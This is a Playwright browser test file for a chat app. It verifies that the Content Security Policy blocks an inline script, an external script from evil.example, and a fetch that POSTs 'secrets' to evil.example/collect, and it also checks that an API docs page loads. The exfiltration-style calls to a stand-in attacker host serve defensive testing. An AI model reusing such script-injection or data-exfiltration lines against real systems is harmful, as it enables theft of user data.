import { expect, test, watch } from "./fixtures.js";

// The other tests check that the policy allows what the app does. These
// check that it stops what it should, and the pages they don't open.

test("scripts and requests from elsewhere are blocked", async ({ browser }) => {
    // Its own context: the blocks here are wanted
    const context = await browser.newContext();
    const logged = [];
    watch(context, logged);
    const page = await context.newPage();
    let reached = false;
    await context.route("https://evil.example/**", (route) => {
        reached = true;
        return route.fulfill({ body: "window.hacked = true", contentType: "text/javascript", headers: { "access-control-allow-origin": "*" } });
    });
    await page.goto("/login");

    const result = await page.evaluate(async () => {
        window.blocked = [];
        document.addEventListener("securitypolicyviolation", (event) => window.blocked.push(event.effectiveDirective));
        const inline = document.createElement("script");
        inline.textContent = "window.hacked = true";
        document.head.append(inline);
        await new Promise((resolve) => {
            const outside = document.createElement("script");
            outside.src = "https://evil.example/steal.js";
            outside.onload = outside.onerror = resolve;
            document.head.append(outside);
        });
        const sent = await fetch("https://evil.example/collect", { method: "POST", body: "secrets" }).then(
            () => true,
            () => false,
        );
        return { sent, hacked: Boolean(window.hacked) };
    });
    expect(result.hacked).toBe(false);
    expect(result.sent).toBe(false);
    await expect
        .poll(() => page.evaluate(() => window.blocked))
        .toEqual(["script-src-elem", "script-src-elem", "connect-src"]);
    // The other tests rely on seeing blocks this way
    await expect.poll(() => logged.length).toBeGreaterThanOrEqual(3);
    expect(reached).toBe(false);
    await context.close();
});

test("the API reference loads", async ({ page }) => {
    await page.goto("/docs");
    await expect(page.getByRole("heading", { name: "ChatApp API" }).first()).toBeVisible({ timeout: 30_000 });
});
